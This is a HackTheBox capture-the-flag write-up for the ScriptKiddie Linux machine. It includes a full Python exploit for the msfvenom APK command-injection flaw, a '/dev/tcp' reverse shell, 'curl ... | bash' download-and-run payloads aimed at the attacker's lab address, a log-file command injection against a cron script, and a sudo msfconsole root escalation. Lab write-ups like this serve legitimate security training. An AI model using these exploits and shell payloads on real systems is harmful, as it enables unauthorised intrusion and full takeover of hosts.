---
title: "Scriptkiddie HackTheBox Writeup: msfvenom RCE and Log Command Injection"
description: >-
  Scriptkiddie HackTheBox Easy Linux machine writeup covering Msfvenom
  Exploitation (CVE-2020-7384) (RCE), Abusing Logs + Cron Job (Command Injection
  and User Pivoting), Abusing Sudoers Privilege (Msfco
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - scriptkiddie
  - msfvenom-exploitation-cve-2020-7384-rce
  - penetration-testing
  - privilege-escalation
---

# Scriptkiddie

{% embed url="https://app.hackthebox.com/machines/ScriptKiddie" %}

{% hint style="warning" %}
Skills:

* Msfvenom Exploitation (CVE-2020-7384) (RCE)
* Abusing Logs + Cron Job (Command Injection and User Pivoting)
* Abusing Sudoers Privilege (Msfconsole Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/{F5894B00-D49B-4471-8274-D07A0CAA39A7}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (671).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.226 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{8D5BC40F-81C5-4A55-AE62-9FFF92E30A33}.png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,5000 10.10.10.226 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{63FFD126-57F4-483C-AD81-03E03F3F7123}.png" alt=""><figcaption></figcaption></figure>

## Port 5000 - Msfvenom APK TCI Exploitation

<figure><img src="../../../.gitbook/assets/image (672).png" alt=""><figcaption></figcaption></figure>

We identify a vulnerable service running on port 5000.

<figure><img src="../../../.gitbook/assets/image (673).png" alt=""><figcaption></figcaption></figure>

We perform a search for associated vulnerabilities:

```bash
searchsploit -m multiple/local/49491.py
```

We find a potential injection via APK.

<figure><img src="../../../.gitbook/assets/{6011D19D-D3E5-4A76-8EA3-4C7A9DA18701}.png" alt="" width="557"><figcaption></figcaption></figure>

**Script d'exploit (msfvenom-exploit.py)**

```bash
python3 msfvenom-exploit.py
```

```python
#!/usr/bin/env python3
import subprocess
import tempfile
import os
from base64 import b64encode

# Change me
payload = 'ping 10.10.14.50'

# b64encode to avoid badchars (keytool is picky)
payload_b64 = b64encode(payload.encode()).decode()
dname = f"CN='|echo {payload_b64} | base64 -d | /bin/bash #"

print(f"[+] Manufacturing evil apkfile")
print(f"Payload: {payload}")
print(f"-dname: {dname}")
print()

tmpdir = tempfile.mkdtemp()
apk_file = os.path.join(tmpdir, "evil.apk")
empty_file = os.path.join(tmpdir, "empty")
keystore_file = os.path.join(tmpdir, "signing.keystore")
storepass = keypass = "password"
key_alias = "signing.key"

# Touch empty_file
open(empty_file, "w").close()

# Create apk_file
subprocess.check_call(["zip", "-j", apk_file, empty_file])
# Generate signing key with malicious -dname
subprocess.check_call(["keytool", "-genkey", "-keystore", keystore_file, "-alias", key_alias, "-storepass", storepass,
                       "-keypass", keypass, "-keyalg", "RSA", "-keysize", "2048", "-dname", dname])

# Sign APK using our malicious dname
subprocess.check_call(["jarsigner", "-sigalg", "SHA1withRSA", "-digestalg", "SHA1", "-keystore", keystore_file,
                       "-storepass", storepass, "-keypass", keypass, apk_file, key_alias])

print()
print(f"[+] Done! apkfile is at {apk_file}")
print(f"Do: msfvenom -x {apk_file} -p android/meterpreter/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -o /dev/null")
```

The script generates a temporary file containing a malicious APK.

<figure><img src="../../../.gitbook/assets/{F0E5A4A6-6373-4429-BC78-68958C379039}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{399AA1A0-CECE-4A7D-AA2C-FC76BF05143A}.png" alt=""><figcaption></figcaption></figure>

**ICMP packet analysis**

We monitor network activity to detect feedback:

```bash
tcpdump -i tun0 icmp -n
```

<figure><img src="../../../.gitbook/assets/image (674).png" alt=""><figcaption></figcaption></figure>

### **RCE exploitation with Msfvenom**

We modify the payload to establish a reverse connection:

```bash
# Change me
payload = 'curl 10.10.14.50 | bash'
```

We create a `index.html` file containing:

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.50/443 0>&1
```

We launch an HTTP server:

```bash
python3 -m http.server 80
```

Then, we listen for the connection on port 443:

```bash
nc -nlvp 443
```

Once the APK is sent and executed on the target machine, we get a remote shell.

<figure><img src="../../../.gitbook/assets/image (675).png" alt=""><figcaption></figcaption></figure>

#### We are improving our terminal for better interactivity:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (676).png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### Pivot to user pwn

We find a script `scanlosers` in the directory of user `pwn`:

```bash
#!/bin/bash

log=/home/kid/logs/hackers

cd /home/pwn/
cat $log | cut -d' ' -f3- | sort -u | while read ip; do
    sh -c "nmap --top-ports 10 -oN recon/${ip}.nmap ${ip} 2>&1 >/dev/null" &
done

if [[ $(wc -l < $log) -gt 0 ]]; then echo -n > $log; fi
```

This script processes logs and executes `nmap`, which could be exploited for privilege escalation.

<figure><img src="../../../.gitbook/assets/image (677).png" alt=""><figcaption></figcaption></figure>

The idea is to inject a command taking advantage of filtering by the third word. We can insert a semicolon `;` followed by a malicious command, such as `curl` to a server controlled by the attacker.

```bash
echo "[2024-03-05 20:20:20] 127.0.0.1; curl http://10.10.14.50 #" > /home/kid/logs/hackers
```

This results in an HTTP request to our server.

<figure><img src="../../../.gitbook/assets/{CE799296-08D8-4265-9132-71F32702905E}.png" alt=""><figcaption></figcaption></figure>

We listen on our machine with:

```bash
nc -nlvp 443
```

Then, we inject a command to obtain a remote shell:

```bash
echo "[2024-03-05 20:20:20] 127.0.0.1; curl http://10.10.14.50 | bash #" > /home/kid/logs/hackers
```

<figure><img src="../../../.gitbook/assets/{506BED82-C812-400F-9CC6-426008FF291E}.png" alt=""><figcaption></figcaption></figure>

### Sudo - Metasploit

We check the `sudo` permissions:

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/{03C8AACD-67A2-4F59-8D25-34A880EE9ED6}.png" alt=""><figcaption></figcaption></figure>

We discover that we can execute `Metasploit` as `root`:

```bash
sudo /opt/metasploit-framework-6.0.9/msfconsole
```

<figure><img src="../../../.gitbook/assets/{3FC227BC-F9F4-45A6-A979-913A8C6AB152}.png" alt=""><figcaption></figcaption></figure>

In `msfconsole`, we open an interactive Ruby shell:

```ruby
irb
```

Then we run a Bash shell:

```ruby
system("/bin/bash")
```

We are now `root` and can read the `root.txt` flag! 🎉

<figure><img src="../../../.gitbook/assets/image (2907).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2909).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2908).png" alt="" width="563"><figcaption></figcaption></figure>
